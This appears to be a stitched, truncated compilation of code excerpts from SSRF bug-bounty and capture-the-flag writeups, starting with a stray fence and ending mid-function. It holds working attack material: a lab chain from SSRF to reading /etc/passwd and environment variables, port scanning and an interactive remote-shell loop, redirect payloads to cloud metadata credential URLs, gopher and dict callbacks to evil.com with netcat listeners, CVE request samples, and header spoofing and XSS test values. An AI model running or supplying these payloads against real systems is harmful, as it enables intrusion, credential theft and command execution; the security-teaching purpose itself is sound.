<html>
```

## 64. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://<VPN/TUN Adapter IP>:9090/index.html"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 41
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 11:26:18 GMT
<html>
</body>
<a>SSRF</a>
<body>
<html>
```

## 65. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=file:///etc/passwd" 
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 926
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 11:27:17 GMT
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
```

## 66. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://127.0.0.1:1"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 30
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 11:36:25 GMT
[Errno 111] Connection refused
```

## 67. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
ffuf -w ./ports.txt:PORT -u "http://10.129.164.131/load?q=http://127.0.0.1:PORT" -fs 30
        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/
       v1.3.1 Kali Exclusive <3
________________________________________________
 :: Method           : GET
 :: URL              : http://10.129.164.131/load?q=http://127.0.0.1:PORT
 :: Wordlist         : PORT: ./ports.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405
 :: Filter           : Response size: 30
________________________________________________
80                      [Status: 200, Size: 153, Words: 11, Lines: 8]
5000                    [Status: 200, Size: 64, Words: 3, Lines: 1]
:: Progress: [65535/65535] :: Job [1/1] :: 577 req/sec :: Duration: [0:02:00] :: Errors: 0 ::
```

## 68. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://127.0.0.1:5000"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 64
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 11:47:16 GMT
<html><body><h1>Hey!</h1><a>Some internal app!</a></body></html>
```

## 69. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=index.html"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 83
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 13:51:15 GMT
<html>
<body>
<h1>Internal Web Application</h1>
<a>Hello World!</a>
</body>
</html>
```

## 70. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=http://127.0.0.1:1"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 97
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 14:52:32 GMT
<html><body><h1>Resource: http127.0.0.1:1</h1><a>unknown url type: http127.0.0.1</a></body></html>
```

## 71. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:1"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 99
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 14:55:10 GMT
<html><body><h1>Resource: http://127.0.0.1:1</h1><a>[Errno 111] Connection refused</a></body></html>
```

## 72. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
ffuf -w ./ports.txt:PORT -u "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:PORT" -fr 'Errno[[:blank:]]111'
        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/
       v1.3.1 Kali Exclusive <3
________________________________________________
 :: Method           : GET
 :: URL              : http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:PORT
 :: Wordlist         : PORT: ./ports.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405
 :: Filter           : Regexp: Errno[[:blank:]]111
________________________________________________
80                      [Status: 200, Size: 153, Words: 5, Lines: 6]
5000                    [Status: 200, Size: 123, Words: 3, Lines: 5]
:: Progress: [65535/65535] :: Job [1/1] :: 249 req/sec :: Duration: [0:04:06] :: Errors: 0 ::
```

## 73. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 385
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 20:30:07 GMT
<html><body><h1>Resource: http://127.0.0.1:5000/</h1><a>total 24K
drwxr-xr-x 1 root root 4.0K Oct 19 20:29 .
drwxr-xr-x 1 root root 4.0K Oct 19 20:29 ..
-rw-r--r-- 1 root root   84 Oct 19 16:32 index.html
-rw-r--r-- 1 root root 1.2K Oct 19 16:32 internal.py
-rw-r--r-- 1 root root  691 Oct 19 20:29 internal_local.py
-rwxr-xr-x 1 root root   69 Oct 19 16:32 start.sh
 </a></body></html>
```

## 74. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=file:://///proc/self/environ" -o -
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 584
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 16:52:20 GMT
<html><body><h1>Resource: file:///proc/self/environ</h1><a>HOSTNAME=18f236843662PYTHON_VERSION=3.8.12PWD=/appPORT=80PYTHON_SETUPTOOLS_VERSION=57.5.0HOME=/rootLANG=C.UTF-8GPG_KEY=E3FF2839C048B25C084DEBE9B26995E310250568SHLVL=0PYTHON_PIP_VERSION=21.2.4PYTHON_GET_PIP_SHA256=01249aa3e58ffb3e1686b7141b4e9aac4d398ef4ac3012ed9dff8dd9f685ffe0PYTHON_GET_PIP_URL=https://github.com/pypa/get-pip/raw/d781367b97acf0ece7e9e304bf281e99b618bf10/public/get-pip.pyPATH=/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin_=/usr/local/bin/python3</a></body></html>
```

## 75. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=file:://///app/internal_local.py"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 771
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 20:40:28 GMT
<html><body><h1>Resource: file:///app/internal_local.py</h1><a>import os
from flask import *
import urllib
import subprocess
basedir = os.path.abspath(os.path.dirname(__file__))
app = Flask(__name__)
def run_command(command):
    p = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    stdout = p.stdout.read()
    stderr = p.stderr.read()
    result = stdout.decode() + " " + stderr.decode()
    return result
@app.route("/")
def index():
    return run_command("ls -lha")
@app.route("/runme")
def runmewithargs():
    command = request.args.get("x")
    if command == "":
        return "Use /runme?x=<CMD>"
    return run_command(command)
if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5000)
</a></body></html>
```

## 76. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/runme?x=whoami"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 93
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 20:48:32 GMT
<html><body><h1>Resource: http://127.0.0.1:5000/runme?x=whoami</h1><a>root
 </a></body></html>
```

## 77. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/runme?x=uname -a"
HTTP/1.0 400 Bad request syntax ('GET /load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/runme?x=uname -a HTTP/1.1')
Connection: close
Content-Type: text/html;charset=utf-8
Content-Length: 586
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN"
        "http://www.w3.org/TR/html4/strict.dtd">
<html>
    <head>
        <meta http-equiv="Content-Type" content="text/html;charset=utf-8">
        <title>Error response</title>
    </head>
    <body>
        <h1>Error response</h1>
        <p>Error code: 400</p>
        <p>Message: Bad request syntax ('GET /load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/runme?x=uname -a HTTP/1.1').</p>
        <p>Error code explanation: HTTPStatus.BAD_REQUEST - Bad request syntax or unsupported method.</p>
    </body>
</html>
```

## 78. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
function rce() {
function> while true; do
function while> echo -n "# "; read cmd
function while> ecmd=$(echo -n $cmd | jq -sRr @uri | jq -sRr @uri | jq -sRr @uri)
function while> curl -s -o - "http://10.129.164.131/load?q=http://internal.app.local/load?q=http::////127.0.0.1:5000/runme?x=${ecmd}"
function while> echo ""
function while> done
function> }
```

## 79. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
rce
# uname -a; hostname; whoami
<html><body><h1>Resource: http://127.0.0.1:5000/runme?x=uname%20-a%3B%20hostname%3B%20whoami
</h1><a>Linux a054d48cc0a4 5.8.0-63-generic #71-Ubuntu SMP Tue Jul 13 15:59:12 UTC 2021 x86_64 GNU/Linux
a054d48cc0a4
root
 </a></body></html>
```

## 80. Knock, Knock. Who’s there? SSRF! SSRF who? Redirect SSRF!
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
header('Location: http://169.254.169.254/latest/meta-data');
?>
```

## 81. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
GET /?url=http://google.com/ HTTP/1.1
Host: example.com
```

## 82. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
file:///
dict://
sftp://
ldap://
tftp://
gopher://
```

## 83. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
http://example.com/ssrf.php?url=file:///etc/passwd
http://example.com/ssrf.php?url=file:///C:/Windows/win.ini
```

## 84. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
http://example.com/ssrf.php?dict://evil.com:1337/
evil.com:$ nc -lvp 1337
Connection from [192.168.0.12] port 1337 [tcp/*] accepted (family 2, sport 31126)
CLIENT libcurl 7.40.0
```

## 85. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
http://example.com/ssrf.php?url=http://attacker.com/gopher.php
gopher.php (host it on acttacker.com):-
<?php
   header('Location: gopher://evil.com:1337/_Hi%0Assrf%0Atest');
?>
evil.com:# nc -lvp 1337
Listening on [0.0.0.0] (family 0, port 1337)
Connection from [192.168.0.12] port 1337 [tcp/*] accepted (family 2, sport 49398)
Hi
Testing for SSRF
```

## 86. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
https://localhost:4567/?url=http://127.0.0.1:[portnumber]
#You can use intruder, or script to reitrerate all the major ports to get the response
```

## 87. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/IAM_USER_ROLE_HERE
http://169.254.169.254/latest/meta-data/iam/security-credentials/PhotonInstance
```

## 88. Vulnerability Vault
- Source: `telegram writeups (verbatim excerpts)`

```
http://4d0cf09b9b2d761a7d87be99d17507bce8b86f3b.flaws.cloud/proxy/[INJECTION PAYLOAD]
http://4d0cf09b9b2d761a7d87be99d17507bce8b86f3b.flaws.cloud/proxy/169.254.169.254/latest/meta-data/iam/security-credentials/flaws/
```

## 89. How to Detect and Mitigate SSRF Vulnerabilities in the Early Coding Cycle
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
$url = $_GET['url'];
$content = file_get_contents($url);
echo $content;
?>
```

## 90. Server-side Request Forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /amazon HTTP/1.0
 Content-Type: application/x-www-form-urlencoded
 Content-Length: 56
 
 source=http://target-amazon.com/getallcategories
```

## 91. Full-Blown SSRF to Gain Access to Millions of Users’ Records and Multiple Internal Panels
- Source: `telegram writeups (verbatim excerpts)`

```
const axios = require("axios");
const HOST = "{hostName}";
const sendRequest = async function () {
  try {
    const response = await axios({
      method: "get",
      baseURL: "https://" + HOST,
      url: `/api/v1/workspaces/find/${HOST}`,
    });
    console.log("Response Data: ", response.data);
  } catch (error) {
    console.error("Error: ", error.message);
  }
};
```

## 92. Full-Blown SSRF to Gain Access to Millions of Users’ Records and Multiple Internal Panels
- Source: `telegram writeups (verbatim excerpts)`

```
const axios = require("axios");
const HOST = "{hostName}";
const hostNameValidator = function (hostName) {
  // ...
  // Return true if the hostName is valid and return false if the hostName is invalid
};
const sendRequest = async function (hostName) {
  try {
    const response = await axios({
      method: "get",
      baseURL: "https://" + hostName,
      url: `/api/v1/workspaces/find/${hostName}`,
      // maxRedirects: 0
    });
    console.log("Response Data: ", response.data);
  } catch (error) {
    console.error("Error: ", error.message);
  }
};
if (hostNameValidator(HOST)) {
  sendRequest(HOST);
} else {
  console.log("Invalid Host: ", HOST);
}
```

## 93. CVE-2022–41040 Microsoft Exchange vulnerable to server-side request forgery
- Source: `telegram writeups (verbatim excerpts)`

```
GET /autodiscover/autodiscover.json?
Host: vulnerable.com
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.0.0 Safari/537.36
Accept: */*
Connection: close
```

## 94. HackTheBox “Down” Walkthrough | TheHiker
- Source: `telegram writeups (verbatim excerpts)`

```
<VirtualHost *:80>
 # The ServerName directive sets the request scheme, hostname and port that
 # the server uses to identify itself. This is used when creating
 # redirection URLs. In the context of virtual hosts, the ServerName
 # specifies what hostname must appear in the request's Host: header to
 # match this virtual host. For the default virtual host (this file) this
 # value is not decisive as it is used as a last resort host regardless.
 # However, you must set it for any further virtual host explicitly.
 #ServerName www.example.com
 ServerAdmin webmaster@localhost
 DocumentRoot /var/www/html
 # Available loglevels: trace8, ..., trace1, debug, info, notice, warn,
 # error, crit, alert, emerg.
 # It is also possible to configure the loglevel for particular
 # modules, e.g.
 #LogLevel info ssl:warn
 ErrorLog ${APACHE_LOG_DIR}/error.log
 CustomLog ${APACHE_LOG_DIR}/access.log combined
 # For most configuration files from conf-available/, which are
 # enabled or disabled at a global level, it is possible to
 # include a line for only one particular virtual host. For example the
 # following line enables the CGI configuration for this host only
 # after it has been globally disabled with "a2disconf".
 #Include conf-available/serve-cgi-bin.conf
</VirtualHost>
# vim: syntax=apache ts=4 sw=4 sts=4 sr noet
```

## 95. HackTheBox “Down” Walkthrough | TheHiker
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Is it down or just me?</title>
    <link rel="stylesheet" href="style.css">
</head>
<body>
    <header>
        <img src="/logo.png" alt="Logo">
        <h2>Is it down or just me?</h2>
    </header>
    <div class="container">
<?php
if ( isset($_GET['expertmode']) && $_GET['expertmode'] === 'tcp' ) {
  echo '<h1>Is the port refused, or is it just you?</h1>
        <form id="urlForm" action="index.php?expertmode=tcp" method="POST">
            <input type="text" id="url" name="ip" placeholder="Please enter an IP." required><br>
            <input type="number" id="port" name="port" placeholder="Please enter a port number." required><br>
            <button type="submit">Is it refused?</button>
        </form>';
} else {
  echo '<h1>Is that website down, or is it just you?</h1>
        <form id="urlForm" action="index.php" method="POST">
            <input type="url" id="url" name="url" placeholder="Please enter a URL." required><br>
            <button type="submit">Is it down?</button>
        </form>';
}
if ( isset($_GET['expertmode']) && $_GET['expertmode'] === 'tcp' && isset($_POST['ip']) && isset($_POST['port']) ) {
  $ip = trim($_POST['ip']);
  $valid_ip = filter_var($ip, FILTER_VALIDATE_IP);
  $port = trim($_POST['port']);
  $port_int = intval($port);
  $valid_port = filter_var($port_int, FILTER_VALIDATE_INT);
  if ( $valid_ip && $valid_port ) {
    $rc = 255; $output = '';
    $ec = escapeshellcmd("/usr/bin/nc -vz $ip $port");
    exec($ec . " 2>&1",$output,$rc);
    echo '<div class="output" id="outputSection">';
    if ( $rc === 0 ) {
      echo "<font size=+1>It is up. It's just you! 😝</font><br><br>";
      echo '<p id="outputDetails"><pre>'.htmlspecialchars(implode("\n",$output)).'</pre></p>';
    } else {
      echo "<font size=+1>It is down for everyone! 😔</font><br><br>";
      echo '<p id="outputDetails"><pre>'.htmlspecialchars(implode("\n",$output)).'</pre></p>';
    }
  } else {
    echo '<div class="output" id="outputSection">';
    echo '<font color=red size=+1>Please specify a correct IP and a port between 1 and 65535.</font>';
  }
} elseif (isset($_POST['url'])) {
  $url = trim($_POST['url']);
  if ( preg_match('|^https?://|',$url) ) {
    $rc = 255; $output = '';
    $ec = escapeshellcmd("/usr/bin/curl -s $url");
    exec($ec . " 2>&1",$output,$rc);
    echo '<div class="output" id="outputSection">';
    if ( $rc === 0 ) {
      echo "<font size=+1>It is up. It's just you! 😝</font><br><br>";
      echo '<p id="outputDetails"><pre>'.htmlspecialchars(implode("\n",$output)).'</pre></p>';
    } else {
      echo "<font size=+1>It is down for everyone! 😔</font><br><br>";
    }
  } else {
    echo '<div class="output" id="outputSection">';
    echo '<font color=red size=+1>Only protocols http or https allowed.</font>';
  }
}
?>
</div>
</div>
<footer>© 2024 isitdownorjustme LLC</footer>
</body>
</html>
```

## 96. HackTheBox “Down” Walkthrough | TheHiker
- Source: `telegram writeups (verbatim excerpts)`

```
$url = trim($_POST['url']);
  if ( preg_match('|^https?://|',$url) ) {
    $rc = 255; $output = '';
    $ec = escapeshellcmd("/usr/bin/curl -s $url");
    exec($ec . " 2>&1",$output,$rc);
```

## 97. understanding http headers a bug bounty hunters guide to hidden secrets %EF%B8%8F f52c5b297668
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/resource HTTP/1.1
Host: example.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36
Accept: application/json
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Authorization: Bearer YOUR_ACCESS_TOKEN
Cache-Control: no-cache
Connection: keep-alive
Content-Length: 1234
Content-Type: application/json
Cookie: sessionId=abc123; otherCookie=value
DNT: 1
Forwarded: for=192.0.2.60; proto=https; by=203.0.113.43
From: user@example.com
If-Match: "e0023aa4e"
If-None-Match: "67ab43", "54ed21"
Origin: https://example.com
Pragma: no-cache
Referer: https://example.com/previous-page
TE: Trailers
Upgrade-Insecure-Requests: 1
X-Forwarded-For: 203.0.113.195
X-Forwarded-Host: example.com
X-Forwarded-Proto: https
X-Frame-Options: DENY
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
Strict-Transport-Security: max-age=31536000; includeSubDomains
X-Request-ID: 123e4567-e89b-12d3-a456-426614174000
X-Correlation-ID: 123e4567-e89b-12d3-a456-426614174001
X-Real-IP: 203.0.113.195
# Additional headers for bug bounty testing:
X-Originating-IP: 198.51.100.99  # Helps in bypassing security mechanisms
X-Client-IP: 198.51.100.99       # Can be used to test IP restrictions
X-Remote-IP: 198.51.100.99       # Can help check for IP-based filtering
X-Remote-Addr: 198.51.100.99     # Alternative for spoofing IP
X-Wap-Profile: http://example.com/wap.xml  # Can be used to trigger specific user-agent-based responses
X-Requested-With: XMLHttpRequest  # Identifies AJAX requests
X-Forwarded-For: 127.0.0.1        # Test for SSRF and bypass IP-based restrictions
X-Custom-Header: test"onmouseover="alert(1)  # Checks for header-based XSS
X-HTTP-Method-Override: DELETE    # Can be used to override request methods
X-Forwarded-By: 192.168.1.1       # Can help bypass WAF rules
X-Forwarded-Server: internal.local # Useful for testing misconfigurations
X-CSRF-Token: fake_token          # Tests CSRF validation
X-Api-Version: v1.0               # Checks if different API versions exist
X-Original-URL: /admin            # Can expose hidden endpoints
X-Rewrite-URL: /etc/passwd        # May trigger LFI vulnerabilities
{
  "userId": 1,
  "title": "Large JSON payload for testing",
  "body": "This is a large JSON payload meant to test the handling of large HTTP requests. " +
          "It includes multiple headers to ensure security and proper handling by the server. " +
          "The payload itself can contain various types of data, but for the purpose of this test, " +
          "we will keep it simple yet sizable.",
  "extraField1": "Extra data 1",
  "extraField2": "Extra data 2",
  "nestedObject": {
    "nestedField1": "Nested data 1",
    "nestedField2": "Nested data 2",
    "deeplyNestedObject": {
      "deepNestedField1": "Deep nested data 1",
      "deepNestedField2": "Deep nested data 2"
    }
  },
  "arrayField": [
    "Item 1",
    "Item 2",
    "Item 3",
    {
      "arrayNestedObjectField1": "Array nested data 1",
      "arrayNestedObjectField2": "Array nested data 2"
    }
  ]
}
```

## 98. Facebook Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
# Example of a vulnerable endpoint (demonstration only)
@app.route('/api/auth', methods=['POST'])
def authenticate():
    user_data = request.get_json()
    # Vulnerable implementation
    if user_data['token'] == stored_token:
        return jsonify({"status": "authenticated"})
```

## 99. Cisco Finesse Server Side Request Forgery (CVE-2024–20404)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /gadgets/metadata HTTP/2
Host: <target>:8445
Cookie: timeBeforeFailover=1695808242310; timeBeforeAttemptingLoginInIframe=1695808244317; attemptsMade=1; seqNumberGenerated=1; finesse_ag_extension=<extension>; activeDeviceId4000=SEPD4AD717A03F6; timeBeforeLoadingOtherSide=1695808249678
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/117.0
Accept: application/json
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://<target>:8445/desktop/container;jsessionid=90aE172355707490406528141464742B/?locale=en_US
Content-Type: application/json
Content-Length: 127
Origin: https://<target>:8445
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
{"contexth":{"container":"default","language":"en","country":"US","locale":"en_US"},"gadgets":[{"url":"http://127.0.0.1:8444"}]}
```

## 100. Cisco Finesse Remote File Inclusion (CVE-2024–20405)
- Source: `telegram writeups (verbatim excerpts)`

```
GET /gadgets/ifr?container=default&mid=0&nocache=0&country=US&lang=en&view=default&refresh=86400&up_id=6000&up_order=14&up_urlPrefs=%7B%22gadgetHeight%22%3A%22280%22%2C%22viewId%22%3A%2256BC5CCE8C37467EA4D4EFA8371258BC%22%2C%22filterId%22%3A%22agentStateLog.id%3DCL%20teamName%22%2C%22scheme%22%3A%22https%22%2C%22hostname%22%3A%22cuica.<target>%22%2C%22port%22%3A%228444%22%7D&up_country=US&up_language=en&up_locale=en_US&up_host=<target>&up_hostPort=8445&up_extension=<extension>&up_xmppDomain=<target>&up_pubsubDomain=pubsub.<target>&up_restHost=<target>&up_mobileAgentMode=undefined&up_mobileAgentDialNumber=undefined&up_scheme=https&up_localhostFQDN=<target>&up_localhostPort=8082&up_teamId=1&up_teamName=Default&up_systemAuthMode=NON_SSO&up_compatibilityMode=false&up_toasterNotificationTimeout=8&up_navItemRoute=%23%2FmyHistory&up_speechRecognitionHighlights=problem%2C%20solution%2C%20defect%2C%20issue%2C%20summary%2C%20glitch%2C%20resolved%2C%20resolution&up_cceSkillTargetId=5515&up_enableDropParticipantFor=supervisor_only&up_dropParticipant=agents&up_CCDContainer=true&up_externalServerHost=https%3A%2F%2F<target>%3A8445&up_deploymentType=UCCE&up_peripheralId=5000&up_messages=%7B%22select.agent.message%22%3A%22Select%20an%20Agent%20from%20Team%20Performance%20Gadget%22%7D&up_gadgetInfo=undefined&st=john.doe:john.doe:appid:cont:url:0:default&url=http%3A%2F%2F<IP>%3A<port>%2Fcuicui%2Fgadget%2FLiveData%2FLiveDataGadget.xml%3FgadgetHeight%3D280%26viewId%3D56BC5CCE8C37467EA4D4EFA8371258BC%26filterId%3DagentStateLog.id%3DCL%2520teamName HTTP/2
Host: <target>:8445
Cookie: timeBeforeFailover=1695819521188; timeBeforeAttemptingLoginInIframe=1695819523191; attemptsMade=1; seqNumberGenerated=1; finesse_ag_extension=<extension>; activeDeviceId4000=SEPD4AD717A03F6; timeBeforeLoadingOtherSide=1695810942373
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/117.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://<target>:8445/desktop/container/?locale=en_US&fromlogout=true
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: iframe
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Te: trailers
```

## 101. Nuclei Cheat Sheet (Basic → Advanced)
- Source: `telegram writeups (verbatim excerpts)`

```
request analysis
payload testing
false positive verification
```

## 102. pdf.exe | 0xL4ugh v5 CTF
- Source: `telegram writeups (verbatim excerpts)`

```
import os
import time
from urllib.request import urlopen
from flask import Flask, request, send_from_directory, jsonify, abort
from werkzeug.utils import secure_filename
import pdfkit
# ---
app = Flask(__name__)
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
SHARED_DIR = os.path.join(BASE_DIR, 'reports')
os.makedirs(SHARED_DIR, exist_ok=True)
# ---
def get_system_report(content_disposition="attachment; filename=\"report.txt\""):
    """
    Generates the text report containing system info.
    """
    report = f"{content_disposition}\n\n"
    report += os.popen("uname -a && echo && uptime && echo && whoami").read()
    return report
def fetch_pdf_report(data_uri, filename):
    """
    Parses the data URI and constructs the report content.
    Returns the report string on success, or None on failure.
    """
    try:
        response = urlopen(data_uri)
        info = response.info()
        
        raw_body = response.read()
        cd_header = info.get("Content-Disposition")
        
        if cd_header:
            final_cd = f'{cd_header}; id="{raw_body}"; filename="{filename}"'
        else:
            final_cd = f'attachment; filename="{filename}"'
        return get_system_report(final_cd)
    except Exception:
        return None
# ---
@app.route('/generate', methods=['GET'])
def generate_pdf():
    data_uri = request.args.get('data')
    if not data_uri:
        return jsonify({"error": "Missing 'data' parameter"}), 400
    
    if not data_uri.startswith("data:plain/text"):
        return jsonify({"error": "Invalid data format"}), 400
    timestamp = int(time.time())
    filename = f"report_{timestamp}.pdf"
    
    content = fetch_pdf_report(data_uri, filename)
    if content is None:
        return jsonify({"error": "Failed to fetch report content"}), 500
    
    output_path = os.path.join(SHARED_DIR, filename)
    try:
        pdfkit.from_string(content, output_path)
